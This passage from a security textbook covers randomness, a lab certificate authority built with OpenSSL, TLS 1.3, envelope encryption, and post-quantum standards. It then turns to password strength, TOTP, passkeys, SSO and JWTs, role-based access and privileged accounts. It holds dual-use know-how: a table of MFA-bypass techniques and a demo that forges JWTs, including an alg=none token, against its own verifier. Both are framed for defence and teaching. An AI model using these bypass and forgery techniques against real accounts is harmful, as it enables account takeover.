**Encrypting to someone.** You can encrypt with a recipient’s public key so only their private key decrypts. In practice this is done as **hybrid encryption**: generate a random symmetric key, encrypt the data with it, and encrypt only that small key with the recipient’s public key. Encrypted email (PGP, S/MIME) and many file-encryption tools work this way.

The weakness of public-key cryptography is the question of whose key you have. If an attacker can swap their public key for your bank’s, they can sit in the middle of every conversation. Certificates exist to answer that question.

### 4.7 Randomness

Keys, salts, nonces, session tokens and password-reset links must be unpredictable. Ordinary random-number generators, built for simulations and games, are not:

```python
import random, secrets

random.seed(2026)                        # the random module is predictable...
print("random module:", [random.randint(0, 9) for _ in range(8)])
random.seed(2026)                        # ...the same seed gives the same "random" numbers
print("same seed:    ", [random.randint(0, 9) for _ in range(8)])

print("secrets token:", len(secrets.token_urlsafe(32)), "characters, 256 bits of randomness")
```

Output:

```text
random module: [1, 5, 8, 8, 1, 3, 9, 9]
same seed:     [1, 5, 8, 8, 1, 3, 9, 9]
secrets token: 43 characters, 256 bits of randomness
```

An attacker who can guess or recover the seed, or who sees enough outputs (Python’s `random` can be reconstructed from 624 consecutive 32-bit outputs), can predict every future value. Always use a **cryptographically secure pseudo-random number generator (CSPRNG)**: `secrets` in Python, `crypto.getRandomValues` in JavaScript, `/dev/urandom` or `getrandom()` on Linux.

### 4.8 Certificates and public key infrastructure

A **digital certificate** binds a public key to an identity, such as a domain name, and is signed by a **certificate authority (CA)** that vouches for the binding. The standard format is **X.509**. Your operating system and browser ship with a list of trusted **root CAs**. Roots sign intermediate CAs, which sign the certificates websites use, forming a **chain of trust**. When you connect to a site, your browser checks that:

1. the certificate chains up to a trusted root, with every signature valid;
2. the name you typed appears in the certificate’s **Subject Alternative Name** field;
3. the current date is within the certificate’s validity period;
4. the certificate has not been revoked;
5. the certificate is allowed for this purpose (server authentication).

Any failure produces a browser warning, and that warning means exactly what it says: you may be talking to an impostor. Clicking through it removes the protection TLS exists to provide.

The whole system is called **public key infrastructure (PKI)**. You can see its pieces by building a tiny private one with OpenSSL. This is how organisations issue certificates for internal systems and labs; public websites get theirs from public CAs.

```console
$ openssl req -x509 -newkey ed25519 -nodes -keyout ca.key -out ca.crt -days 3650 -subj "/CN=Bakery Lab Root CA"
$ openssl req -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -keyout server.key -out server.csr -subj "/CN=shop.bakery.test"
$ printf "subjectAltName=DNS:shop.bakery.test,DNS:localhost\nextendedKeyUsage=serverAuth\n" > ext.cnf
$ openssl x509 -req -in server.csr -CA ca.crt -CAkey ca.key -CAcreateserial -out server.crt -days 90 -extfile ext.cnf
Certificate request self-signature ok
subject=CN = shop.bakery.test
$ openssl x509 -in server.crt -noout -subject -issuer -dates -ext subjectAltName
subject=CN = shop.bakery.test
issuer=CN = Bakery Lab Root CA
notBefore=Dec 23 02:14:43 2026 GMT
notAfter=Mar 23 02:14:43 2027 GMT
X509v3 Subject Alternative Name: 
    DNS:shop.bakery.test, DNS:localhost
$ openssl verify -CAfile ca.crt server.crt
server.crt: OK
```

The first command creates a root CA with a self-signed certificate. The second creates the server’s key pair and a **certificate signing request (CSR)**, which carries the public key and requested name. The third has the CA sign it, adding the names and purpose. The private keys (`ca.key`, `server.key`) never leave the machine that created them; protecting the CA key is the most important job in any PKI, because whoever holds it can issue certificates for anything.

Several developments have made the public web PKI safer. **Let’s Encrypt**, launched in 2015, issues free certificates automatically through the ACME protocol, which removed cost as an excuse for unencrypted sites. **Certificate Transparency** requires public CAs to log every certificate they issue in public, append-only logs, so domain owners can spot certificates issued for their domains without permission. And certificate lifetimes are shrinking so that mistakes and stolen keys expire sooner: under a CA/Browser Forum decision of April 2025, the maximum lifetime for public TLS certificates fell to 200 days from 15 March 2026 and will reach 47 days in March 2029, which makes automated renewal essential ([CA/Browser Forum Ballot SC081v3](https://cabforum.org/2025/04/11/ballot-sc081v3-introduce-schedule-of-reducing-validity-and-data-reuse-periods/)). Revocation, the mechanism for cancelling a certificate early, has always worked poorly on the web, which is one reason short lifetimes are favoured.

### 4.9 TLS: putting it all together

**Transport Layer Security (TLS)** is the protocol behind HTTPS and most other encrypted network traffic. Its current version, **TLS 1.3** (RFC 8446, 2018), combines every building block in this chapter. A simplified handshake:

1. The client sends a hello with the cipher suites it supports and a key-agreement public key (typically X25519).
2. The server replies with its own key-agreement public key. Both sides now compute a shared secret, and everything after this point is encrypted.
3. The server sends its certificate chain and a signature over the handshake, made with the certificate’s private key, proving it owns the certificate.
4. The client validates the certificate chain and name, and checks the signature.
5. Both sides derive symmetric session keys and switch to AEAD encryption (AES-GCM or ChaCha20-Poly1305) for the application data.

Because the key agreement uses fresh, temporary keys for every connection, TLS 1.3 provides **forward secrecy**: if the server’s long-term private key is stolen later, past recorded sessions still cannot be decrypted. TLS 1.3 also removed the weak options that had caused trouble in older versions. TLS 1.0 and 1.1 are deprecated, and SSL, its predecessor, is long dead, though people still say “SSL certificate”.

You can watch a TLS 1.3 handshake on your own machine with the lab certificates from Section 4.8. Start a test server in one terminal:

```console
$ openssl s_server -accept 127.0.0.1:8443 -cert server.crt -key server.key -www -quiet
```

Then connect to it from another:

```console
$ echo | openssl s_client -connect 127.0.0.1:8443 -brief -CAfile ca.crt -verify_hostname localhost
CONNECTION ESTABLISHED
Protocol version: TLSv1.3
Ciphersuite: TLS_AES_256_GCM_SHA384
Peer certificate: CN = shop.bakery.test
Hash used: SHA256
Signature type: ECDSA
Verification: OK
Verified peername: localhost
Server Temp Key: X25519, 253 bits
DONE
```

Every line maps to a step: TLS 1.3, AES-256-GCM for the data, an ECDSA signature from the server’s P-256 key, a verified chain and name, and a temporary X25519 key for forward secrecy. (The output also included a harmless notice, `Can't use SSL_get_servername`, from the test server; it is omitted here.)

Now see what happens when validation fails. Asking for the wrong name, or connecting without trusting the lab CA:

```console
$ echo | openssl s_client -connect 127.0.0.1:8443 -brief -CAfile ca.crt -verify_hostname wrong.example
depth=0 CN = shop.bakery.test
verify error:num=62:hostname mismatch
CONNECTION ESTABLISHED
...
$ echo | openssl s_client -connect 127.0.0.1:8443 -brief
depth=0 CN = shop.bakery.test
verify error:num=20:unable to get local issuer certificate
...
```

`s_client` is a diagnostic tool, so it reports the error and carries on. A browser, or any correctly written program, stops at this point. A shocking amount of real software does not, because a developer once disabled certificate verification to get past a test error and the setting shipped. Disabling verification turns TLS into encryption with an unknown party, which is exactly what a man-in-the-middle needs.

Two more web mechanisms complete the picture. **HTTP Strict Transport Security (HSTS)** is a response header telling browsers to use only HTTPS for a site for a set period, which defeats attacks that downgrade a first plain-HTTP visit. And modern sites should redirect all HTTP requests to HTTPS.

### 4.10 Encryption at rest and key management

Encryption in transit protects data moving across networks. **Encryption at rest** protects stored data: full-disk encryption (BitLocker on Windows, FileVault on macOS, LUKS on Linux) protects lost or stolen devices; database and storage encryption protect against stolen backups and disks. Encryption at rest does not protect against an attacker who has compromised the running system, because the system decrypts data for anyone it believes is authorised. It protects the media, not the application.

Keys need a full **lifecycle**: secure generation, distribution, storage, use, rotation, revocation and destruction. Large organisations keep master keys in a **hardware security module (HSM)**, a tamper-resistant device that performs cryptographic operations without ever revealing the keys, or in a cloud **key management service (KMS)** built on HSMs. Applications rarely encrypt data directly with a master key. Instead they use **envelope encryption**: each item is encrypted with its own data key, and the data key is encrypted (“wrapped”) with the master key and stored next to the data.

```python
"""Envelope encryption: encrypt data with a data key, encrypt the data key with a master key."""
import os, json, base64
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

b64 = lambda b: base64.b64encode(b).decode()

# In production the master key lives in a key management service or HSM and never leaves it.
master_key = AESGCM.generate_key(bit_length=256)

def encrypt_backup(data: bytes) -> dict:
    data_key = AESGCM.generate_key(bit_length=256)          # fresh key per backup
    n1, n2 = os.urandom(12), os.urandom(12)
    return {
        "ciphertext": b64(n1 + AESGCM(data_key).encrypt(n1, data, b"backup-v1")),
        "wrapped_key": b64(n2 + AESGCM(master_key).encrypt(n2, data_key, b"key-v1")),
    }

def decrypt_backup(blob: dict) -> bytes:
    wk = base64.b64decode(blob["wrapped_key"])
    data_key = AESGCM(master_key).decrypt(wk[:12], wk[12:], b"key-v1")
    ct = base64.b64decode(blob["ciphertext"])
    return AESGCM(data_key).decrypt(ct[:12], ct[12:], b"backup-v1")

customers = b"name,email\nAda,ada@example.com\nGrace,grace@example.com\n"
blob = encrypt_backup(customers)
print("stored fields:", list(blob))
print("wrapped key is", len(base64.b64decode(blob["wrapped_key"])), "bytes")
print(decrypt_backup(blob).decode(), end="")
```

Output:

```text
stored fields: ['ciphertext', 'wrapped_key']
wrapped key is 60 bytes
name,email
Ada,ada@example.com
Grace,grace@example.com
```

The wrapped key is 60 bytes: a 12-byte nonce, the 32-byte data key and a 16-byte tag. Envelope encryption has three practical benefits. The master key never touches the data, so it can stay inside the HSM. Rotating the master key means rewrapping small data keys rather than re-encrypting terabytes. And access to the master key, which every decryption needs, can be controlled and logged in one place. Cloud storage services do exactly this behind the scenes when you enable encryption with a customer-managed key.

### 4.11 How cryptography fails in practice

The mathematics is rarely the weak point. These mistakes are.

| Mistake | Why it is dangerous | Do this instead |
| --- | --- | --- |
| Treating encoding as encryption | Base64 and hex are reversible by anyone: `cGFzc3dvcmQ9U3VuZmxvd2VyNDI=` decodes instantly to `password=Sunflower42` | Use real encryption with a key |
| Inventing an algorithm or protocol | Amateur designs fall to known attacks | Use standard algorithms through a reputable library |
| Hard-coding keys in source code | Code is copied, shared and pushed to public repositories, where bots harvest secrets within minutes | Keep keys in a secrets manager or KMS; scan repositories for secrets |
| Storing passwords with a fast or unsalted hash | Billions of guesses per second | Argon2id, scrypt, bcrypt or PBKDF2 with strong settings |
| Reusing a nonce with AES-GCM | Breaks confidentiality and integrity | Random 96-bit nonces or counters; rotate keys |
| Using ECB mode or encryption without authentication | Leaks patterns; allows tampering | AEAD: AES-GCM or ChaCha20-Poly1305 |
| Using `random` for tokens or keys | Predictable | A CSPRNG such as Python’s `secrets` |
| Disabling certificate verification | Enables man-in-the-middle attacks | Fix the certificate, or trust a specific internal CA properly |
| Comparing secrets with `==` | Timing side channels | Constant-time comparison |
| Keeping MD5, SHA-1, TLS 1.0 or small RSA keys “for compatibility” | Known practical attacks | Maintain an inventory of cryptography in use and upgrade it |

That last row has a name: **crypto agility**, the ability to swap algorithms without rebuilding systems. It matters now because of quantum computing.

### 4.12 Post-quantum cryptography

A sufficiently large quantum computer running Shor’s algorithm would break RSA and elliptic-curve cryptography, which protect almost all key exchange and signatures today. Nobody has built one that large, and estimates of when someone might vary widely. The concern is urgent anyway because of **harvest now, decrypt later**: an adversary can record encrypted traffic today and decrypt it once a capable machine exists, so data that must stay secret for many years is already at risk. Symmetric algorithms and hashes are much less affected; doubling key sizes (AES-256) is enough.

After an eight-year public competition, NIST published the first three post-quantum standards on 13 August 2024: **FIPS 203 (ML-KEM)** for key establishment, based on the CRYSTALS-Kyber algorithm, and **FIPS 204 (ML-DSA)** and **FIPS 205 (SLH-DSA)** for digital signatures, based on CRYSTALS-Dilithium and SPHINCS+ ([NIST announcement](https://www.nist.gov/news-events/news/2024/08/nist-releases-first-3-finalized-post-quantum-encryption-standards)). Deployment is already under way: major browsers and content-delivery networks negotiate a **hybrid** key exchange combining X25519 with ML-KEM, so a connection is safe if either algorithm holds. For most organisations the practical tasks are to inventory where cryptography is used, prioritise data with long secrecy requirements, and make sure vendors have post-quantum plans.

### Exercises

1. Explain the difference between hashing, encryption and encoding, with one appropriate use of each.
2. A colleague proposes storing passwords as SHA-256 hashes “because SHA-256 is unbroken”. Explain what is wrong with the reasoning and what to use instead.
3. Modify `passwords.py` to use `PasswordHasher(time_cost=6, memory_cost=131072)`. Measure the time per hash and explain the trade-off for a website with many logins per second.
4. A shop receives a webhook claiming an order is paid. Describe exactly what the shop must check, using HMAC, before shipping the goods, and why the comparison must be constant-time.
5. Using the `AESGCM` example, show by experiment that decrypting with a different key raises `InvalidTag`. Then explain why reusing a nonce is dangerous even though decryption still works.
6. Alice wants to send Bob a large file that only Bob can read, and Bob wants to be sure it came from Alice. Using the building blocks in Section 4.6, describe the steps and which keys are used at each.
7. Build the lab PKI from Section 4.8 yourself, then issue a second server certificate for `api.bakery.test` valid for 30 days. Confirm `openssl verify` accepts it, and show that a certificate signed by a different CA you create is rejected.
8. List the five checks a browser makes on a certificate, and for each describe an attack it prevents.
9. Why does TLS 1.3 provide forward secrecy, and why does that matter if a server’s private key is stolen?
10. A company stores 15-year medical records encrypted with RSA-2048 key exchange in transit. Explain the harvest-now-decrypt-later concern and recommend two actions.

### Key takeaways

- Hashes fingerprint data; MACs and signatures prove origin; encryption hides content. Know which one a problem needs.
- Store passwords only with salted, slow, memory-hard functions such as Argon2id.
- Use authenticated encryption (AES-GCM, ChaCha20-Poly1305), never ECB, and never reuse a nonce.
- Public-key cryptography solves key distribution and enables signatures; certificates and PKI tie public keys to identities.
- TLS 1.3 combines key agreement, certificates, signatures and AEAD, with forward secrecy. Never disable certificate verification.
- Most cryptographic failures are misuse: home-made schemes, hard-coded keys, weak randomness and outdated algorithms.
- Quantum computing threatens today’s public-key algorithms; NIST’s post-quantum standards are being deployed now, often in hybrid form.

## Chapter 5: Identity and access management

Identity has become the new perimeter. When staff work from anywhere and data lives in dozens of cloud services, the most important security question is no longer “is this request coming from inside the building?” but “who is this, can they prove it, and what should they be allowed to do?” Stolen and abused credentials sit near the top of every breach report, so this chapter on **identity and access management (IAM)** covers the controls that stop the largest share of real attacks.

### 5.1 The identity lifecycle

Every account has a life, and most identity failures happen at the transitions. Organisations describe it as **joiner, mover, leaver**:

- **Joiner**: a new person gets an identity and the access their role needs, ideally granted automatically from the HR system rather than by copying a colleague’s permissions (“make her account like Tom’s” gives her everything Tom ever accumulated).
- **Mover**: someone changes role. They should gain the new role’s access and lose the old one’s. In practice they usually just gain, so long-serving staff collect far more access than any one job needs, a problem called **privilege creep**.
- **Leaver**: someone leaves. Every account must be disabled promptly, including in cloud services outside the central directory. Former employees and contractors with live accounts are a constant source of incidents.

Two processes keep the lifecycle honest. **Access reviews** periodically ask managers to confirm that each person’s access is still needed. **Single sources of truth**, usually a central directory connected to HR, mean that disabling one record disables access everywhere.

Not every identity is a person. **Non-human identities** such as service accounts, API keys, cloud roles and the credentials used by automation and AI agents now outnumber human accounts in most organisations by a wide margin. They often have broad permissions, never-expiring secrets and no owner, which makes them attractive targets. Treat them with the same lifecycle discipline: an owner, least privilege, rotation and removal when no longer needed.

### 5.2 Authentication factors

Authentication proves a claimed identity using one or more **factors**, traditionally grouped into three kinds:

| Factor | Examples | Weaknesses |
| --- | --- | --- |
| Something you know | Password, PIN, answers to security questions | Guessed, reused, phished, leaked in breaches |
| Something you have | Phone with an authenticator app, hardware security key, smart card | Lost or stolen; SMS codes intercepted by SIM swap |
| Something you are | Fingerprint, face, voice | Cannot be changed if copied; false matches; privacy concerns |

Location and behaviour (typing rhythm, usual login times, device) are sometimes counted as further signals. **Multi-factor authentication (MFA)** requires factors from at least two different kinds. Two passwords are not MFA; a password and a code from your phone are.

### 5.3 Passwords: what actually makes them strong

Passwords will be with us for years yet, so it is worth knowing what makes one strong. The answer is not complexity rules but **unpredictability**, which for a randomly generated password can be measured in bits of entropy: the base-2 logarithm of the number of equally likely possibilities. Each extra bit doubles an attacker’s work.

```python
"""Estimate the strength of RANDOMLY generated passwords and passphrases."""
import math, secrets, string

def bits(pool_size, length):
    return length * math.log2(pool_size)

print(f"8 random lowercase letters:      {bits(26, 8):5.1f} bits")
print(f"8 random printable characters:   {bits(94, 8):5.1f} bits")
print(f"16 random printable characters:  {bits(94, 16):5.1f} bits")
print(f"4 random words from 7,776:       {bits(7776, 4):5.1f} bits")
print(f"6 random words from 7,776:       {bits(7776, 6):5.1f} bits")

# Guessing time at 100 billion guesses per second (a fast hash on a GPU rig)
def human(seconds):
    for unit, size in [("years", 31_557_600), ("days", 86_400), ("hours", 3_600)]:
        if seconds >= size:
            return f"{seconds / size:,.1f} {unit}"
    return f"{seconds:.1f} seconds"

for label, b in [("8 lowercase", bits(26, 8)), ("8 printable", bits(94, 8)),
                 ("4 words", bits(7776, 4)), ("6 words", bits(7776, 6))]:
    seconds = 2 ** b / 2 / 1e11          # on average, half the space is searched
    print(f"{label:12} average time to guess: {human(seconds)}")

alphabet = string.ascii_letters + string.digits + string.punctuation
print("example generated password:", "".join(secrets.choice(alphabet) for _ in range(16)))
```

Output (the generated password will differ):

```text
8 random lowercase letters:       37.6 bits
8 random printable characters:    52.4 bits
16 random printable characters:  104.9 bits
4 random words from 7,776:        51.7 bits
6 random words from 7,776:        77.5 bits
8 lowercase  average time to guess: 1.0 seconds
8 printable  average time to guess: 8.5 hours
4 words      average time to guess: 5.1 hours
6 words      average time to guess: 35,027.0 years
example generated password: )%62I5Uz^zzZ;}4-
```

The 7,776-word list is the standard **diceware** list, where five dice rolls pick one word. The lesson is that length beats complexity: six random common words are far stronger than eight random symbols and far easier to type. The calculation assumes an attacker who has stolen a database of fast hashes; against a slow hash like Argon2id (Chapter 4) or an online login form that limits attempts, every password lasts vastly longer.

These figures apply only to passwords chosen randomly by a machine or dice. Human-chosen passwords are far weaker than their length suggests, because people follow patterns (a capitalised word, a year, an exclamation mark), and cracking tools try those patterns first. `Summer2026!` has 11 characters from all four character classes and would be among the first million guesses.

Modern guidance reflects this. NIST Special Publication 800-63B-4, finalised in July 2025, requires verifiers to:

- require passwords of at least 15 characters when the password is the only factor, and at least 8 when it is part of multi-factor authentication, and permit at least 64;
- **not** impose composition rules such as “one uppercase, one number, one symbol”;
- **not** force periodic password changes, only changes when there is evidence of compromise;
- check new passwords against lists of commonly used, expected or breached passwords;
- allow pasting, so password managers work.

([NIST SP 800-63B-4](https://pages.nist.gov/800-63-4/sp800-63b.html)). Forced rotation and complexity rules were dropped because research showed they push people towards predictable patterns (`Spring2026!` becomes `Summer2026!`) without improving security.

Checking against breached passwords can be done without revealing the password, using a technique called **k-anonymity**. The Have I Been Pwned service holds over a billion breached passwords. A client hashes the candidate with SHA-1 and sends only the first five hexadecimal characters; the service returns every breached hash starting with those characters, and the client looks for its own suffix locally:

```python
"""k-anonymity: check a password against a breach corpus without revealing it."""
import hashlib

digest = hashlib.sha1(b"password").hexdigest().upper()
prefix, suffix = digest[:5], digest[5:]
print("full SHA-1:   ", digest)
print("send only:    ", prefix, "(shared by hundreds of other hashes)")
print("compare local:", suffix)
```

Output:

```text
full SHA-1:    5BAA61E4C9B93F3F0682250B6CF8331B7EE68FD8
send only:     5BAA6 (shared by hundreds of other hashes)
compare local: 1E4C9B93F3F0682250B6CF8331B7EE68FD8
```

The service never learns which of the hundreds of matching hashes, if any, you were asking about. (The request itself, to the public range endpoint documented on the Have I Been Pwned site, was not sent while writing this book.)

The single most useful password habit is a **password manager**: an application that generates a different random password for every site, stores them encrypted behind one strong master password, and fills them in only on the right site. It defeats reuse, weak choices and many phishing pages (a manager will not offer to fill your bank password on a look-alike domain).

### 5.4 Multi-factor authentication, and how attackers get around it

MFA blocks the great majority of attacks that rely on stolen passwords. Not all MFA is equal, though, and attackers have adapted.

**One-time codes** from an authenticator app use the **TOTP** algorithm (time-based one-time password, RFC 6238). Your phone and the server share a secret, delivered once as a QR code. Every 30 seconds, both compute an HMAC of the current time step with that secret and turn it into a six-digit number. Because it is built from HMAC (Section 4.4), it fits in a few lines:

```python
"""Time-based one-time passwords (RFC 6238), built from HMAC in a few lines."""
import hmac, hashlib, struct, time, base64

def hotp(key: bytes, counter: int, digits=6, algo=hashlib.sha1) -> str:
    mac = hmac.new(key, struct.pack(">Q", counter), algo).digest()
    offset = mac[-1] & 0x0F                                   # dynamic truncation
    code = int.from_bytes(mac[offset:offset + 4], "big") & 0x7FFFFFFF
    return str(code % 10 ** digits).zfill(digits)

def totp(key: bytes, at=None, step=30, digits=6) -> str:
    t = time.time() if at is None else at
    return hotp(key, int(t // step), digits)

# Check against the published test vectors in RFC 6238, Appendix B
rfc_key = b"12345678901234567890"
for t, expected in [(59, "94287082"), (1111111109, "07081804"), (2000000000, "69279037")]:
    got = totp(rfc_key, at=t, digits=8)
    print(f"T={t:<11} {got}  {'matches RFC' if got == expected else 'MISMATCH'}")

# What an authenticator app does with the secret from a QR code
secret_b32 = "JBSWY3DPEHPK3PXP"                   # a well-known demo secret
key = base64.b32decode(secret_b32)
print("code for 2026-12-23 09:00:00 UTC:", totp(key, at=1798016400))
```

Output:

```text
T=59          94287082  matches RFC
T=1111111109  07081804  matches RFC
T=2000000000  69279037  matches RFC
code for 2026-12-23 09:00:00 UTC: 293427
```

The implementation reproduces the RFC’s official test vectors exactly. It also reveals TOTP’s weakness: the code is just a number a person types. Anything that can trick a person into typing a password can trick them into typing the code too.

The main ways attackers defeat MFA:

| Technique | How it works | Defence |
| --- | --- | --- |
| SIM swapping | The attacker persuades a mobile carrier to move the victim’s number to a new SIM, then receives their SMS codes | Avoid SMS codes for important accounts; carrier account PINs |
| Real-time phishing (adversary in the middle) | A phishing kit sits between the victim and the real site, relaying the password and the code as they are typed, and steals the logged-in session cookie | Phishing-resistant MFA (passkeys, security keys) |
| MFA fatigue (push bombing) | The attacker, holding a stolen password, triggers dozens of push approvals, often at night, until the victim taps “approve” to make it stop | Number matching (type the number shown on screen), limits on prompts, reporting |
| Help-desk social engineering | The attacker phones the help desk pretending to be the victim and asks for an MFA reset | Strict identity verification for resets, such as video calls or manager confirmation |
| Session or token theft | Malware on the device steals browser cookies or tokens after login, so no login is needed | Device security, short session lifetimes, binding tokens to devices |

Several of the most damaging intrusions of recent years used these techniques against large companies, often combining a phone call to the help desk with push bombing. The lesson is that MFA is essential but not invincible, and the strongest forms resist phishing outright.

### 5.5 Passkeys and phishing-resistant authentication

**Passkeys** are the industry’s replacement for passwords, built on the **FIDO2** standards from the FIDO Alliance and the W3C, whose web part is called **WebAuthn**. When you register a passkey with a site, your device creates a new key pair for that site alone. The private key stays on the device or in your platform’s encrypted password manager, protected by your fingerprint, face or device PIN; the site stores only the public key. To log in, the site sends a random challenge, your device signs it with the private key after you unlock it, and the site verifies the signature (Section 4.6).

Three properties make passkeys far stronger than passwords plus codes:

- **Nothing secret is stored on the server.** A breach of the site’s database leaks only public keys, which are useless to attackers.
- **Nothing secret is typed.** There is no password to reuse or guess.
- **Phishing resistance.** The browser tells the device which website is asking, and the device will only sign for the exact site the passkey was created for. A look-alike domain gets nothing, however convincing it is. Real-time phishing kits are defeated because the signature is bound to the real site’s origin.

Hardware **security keys** (small USB or NFC devices) use the same protocols and are favoured for high-risk accounts and administrators. Passkeys synced through Apple, Google, Microsoft and password-manager accounts make the same protection practical for ordinary users. Recovery is the remaining weak point: an account that falls back to an SMS code when the passkey is lost is only as strong as that fallback.

### 5.6 Single sign-on and federation

Remembering a separate account for every application is bad for users and for security. **Single sign-on (SSO)** lets a person log in once to an **identity provider (IdP)**, such as Microsoft Entra ID, Okta or Google Workspace, which then vouches for them to many applications (the **service providers** or relying parties). One strong login with phishing-resistant MFA protects everything, and disabling one account removes access everywhere, which fixes the leaver problem. The trade-off is concentration: the identity provider becomes the most valuable target in the organisation and must be protected accordingly.

Three protocols do most of the work, and they are easy to confuse.

| Protocol | Purpose | Format | Typical use |
| --- | --- | --- | --- |
| **SAML 2.0** | Authentication (who the user is) | XML assertions signed by the IdP | Enterprise SSO into business web applications |
| **OAuth 2.0** | Delegated **authorisation** (what an app may do on a user’s behalf) | Access tokens | “Allow this app to read your calendar”; API access |
| **OpenID Connect (OIDC)** | Authentication layered on OAuth 2.0 | Signed ID tokens, usually JWTs | “Sign in with Google”; modern web and mobile SSO |

The distinction between OAuth and OIDC matters. OAuth answers “may this application access these resources?”, not “who is this person?”. Using a bare OAuth access token as proof of identity has caused real vulnerabilities. A related attack, **consent phishing**, tricks users into granting a malicious application OAuth access to their mail or files; no password is stolen, and changing the password does not revoke the grant.

Many of these systems carry identity in **JSON Web Tokens (JWTs)**: three base64url-encoded parts (a header, a set of claims and a signature) joined by dots. A JWT is signed, not encrypted, so anyone holding it can read it. Its security depends entirely on the receiving server checking the signature correctly:

```python
"""A JSON Web Token is signed, not encrypted: anyone can read it, nobody can alter it."""
import base64, hashlib, hmac, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def unb64url(text: str) -> bytes:
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))

SECRET = b"server-side-signing-key-keep-me-out-of-git"

def make_token(claims: dict) -> str:
    header = b64url(json.dumps({"alg": "HS256", "typ": "JWT"}).encode())
    body = b64url(json.dumps(claims).encode())
    sig = hmac.new(SECRET, f"{header}.{body}".encode(), hashlib.sha256).digest()
    return f"{header}.{body}.{b64url(sig)}"

def check_token(token: str) -> dict:
    header, body, sig = token.split(".")
    if json.loads(unb64url(header)).get("alg") != "HS256":   # never trust the token's choice
        raise ValueError("unexpected algorithm")
    expected = hmac.new(SECRET, f"{header}.{body}".encode(), hashlib.sha256).digest()
    if not hmac.compare_digest(expected, unb64url(sig)):
        raise ValueError("bad signature")
    return json.loads(unb64url(body))

token = make_token({"sub": "rosa", "role": "staff", "exp": 1798020000})
print(token)
print("anyone can read the claims:", unb64url(token.split(".")[1]).decode())
print("server verifies:", check_token(token))

# An attacker edits the claims to make themselves an admin
h, b, s = token.split(".")
forged_body = b64url(json.dumps({"sub": "rosa", "role": "admin", "exp": 1798020000}).encode())
try:
    check_token(f"{h}.{forged_body}.{s}")
except ValueError as e:
    print("forged token:", e)

# ...or claims the token needs no signature at all
none_header = b64url(json.dumps({"alg": "none", "typ": "JWT"}).encode())
try:
    check_token(f"{none_header}.{forged_body}.")
except ValueError as e:
    print("alg=none token:", e)
```

Output:

```text
eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCJ9.eyJzdWIiOiAicm9zYSIsICJyb2xlIjogInN0YWZmIiwgImV4cCI6IDE3OTgwMjAwMDB9.YVU-g4qu3IpzJS2y7BAQZzq0t3WwL39osbuwOd2xMbI
anyone can read the claims: {"sub": "rosa", "role": "staff", "exp": 1798020000}
server verifies: {'sub': 'rosa', 'role': 'staff', 'exp': 1798020000}
forged token: bad signature
alg=none token: unexpected algorithm
```

This is a teaching implementation; real systems should use a maintained library. It illustrates two famous classes of JWT bug. Some early libraries accepted tokens whose header said `"alg": "none"`, meaning unsigned, so attackers simply removed the signature. Others let the token’s header choose the algorithm, which enabled tricks such as verifying an HMAC signature using the server’s public RSA key as the secret. The fix is the line marked “never trust the token’s choice”: the server decides which algorithm it accepts. A real verifier must also check the expiry (`exp`), the issuer and the intended audience, which this example leaves as an exercise. And because anyone can read the claims, never put secrets in a JWT.

### 5.7 Authorisation models

Once a user is authenticated, the system must decide what they may do. Several models exist.

| Model | Who decides | How | Typical use |
| --- | --- | --- | --- |
| **Discretionary access control (DAC)** | The owner of each resource | Owners grant access to others, as with file permissions or document sharing | Desktop operating systems, file shares, cloud documents |
| **Mandatory access control (MAC)** | A central policy the user cannot change | Labels such as Secret or Top Secret on users and data | Military and government systems; SELinux |
| **Role-based access control (RBAC)** | Administrators define roles | Permissions are attached to roles, and users are given roles | Most business applications |
| **Attribute-based access control (ABAC)** | Policies over attributes | Rules combine user, resource and context attributes, such as “managers in the finance department, on a managed device, during working hours” | Fine-grained, context-aware decisions; zero trust |
| **Relationship-based access control (ReBAC)** | The relationships between users and objects | “Editors of a folder may edit documents in it” | Collaboration apps, social networks |

RBAC is the workhorse. A minimal version with deny-by-default behaviour:

```python
"""Role-based access control with a deny-by-default check on every request."""
ROLE_PERMISSIONS = {
    "staff":   {"orders:read", "products:read"},
    "manager": {"orders:read", "orders:refund", "products:read", "products:edit"},
    "admin":   {"orders:read", "orders:refund", "products:read", "products:edit", "users:manage"},
}
USER_ROLES = {"rosa": {"admin"}, "tom": {"manager"}, "lia": {"staff"}}

def allowed(user: str, permission: str) -> bool:
    roles = USER_ROLES.get(user, set())               # unknown users get no roles
    return any(permission in ROLE_PERMISSIONS.get(r, set()) for r in roles)

for user, perm in [("lia", "orders:read"), ("lia", "orders:refund"),
                   ("tom", "orders:refund"), ("tom", "users:manage"), ("eve", "orders:read")]:
    print(f"{user:4} {perm:15} {'ALLOW' if allowed(user, perm) else 'deny'}")
```

Output:

```text
lia  orders:read     ALLOW
lia  orders:refund   deny
tom  orders:refund   ALLOW
tom  users:manage    deny
eve  orders:read     deny
```

Notice the fail-safe defaults: an unknown user or unknown role gets nothing. Notice also what RBAC alone cannot express: whether `lia` may read *this particular* order. Checks on individual objects (is this order hers, or her shop’s?) must be added in the application, and forgetting them is the most common serious web vulnerability, which Chapter 7 explores.

The **separation of duties** principle, a form of separation of privilege, applies to roles as well: no single role should be able to both create a supplier and approve payments to it.

### 5.8 Privileged access management

Administrator accounts can change everything, so attackers hunt for them above all else. **Privileged access management (PAM)** is the set of controls that protect them:

- **Separate admin accounts.** Administrators use an ordinary account for email and browsing, and a separate privileged account only for administration, ideally from a dedicated, hardened device. Phishing the everyday account then does not yield admin rights.
- **Just-in-time access.** Instead of permanent admin rights, staff request elevated access for a specific task and time window, with approval and automatic expiry. Standing privilege that does not exist cannot be stolen.
- **Credential vaulting.** Shared and service passwords are kept in a vault that rotates them automatically and records who checked them out.
- **Session recording and monitoring** for privileged actions.
- **Break-glass accounts.** A small number of emergency accounts, with long random credentials stored offline and alerts on any use, for when normal login systems fail.
- **Local administrator password randomisation.** Every machine’s built-in admin account gets a unique, rotated password, so one stolen password does not unlock every machine. Microsoft’s LAPS does this for Windows.

### 5.9 Directories and Active Directory

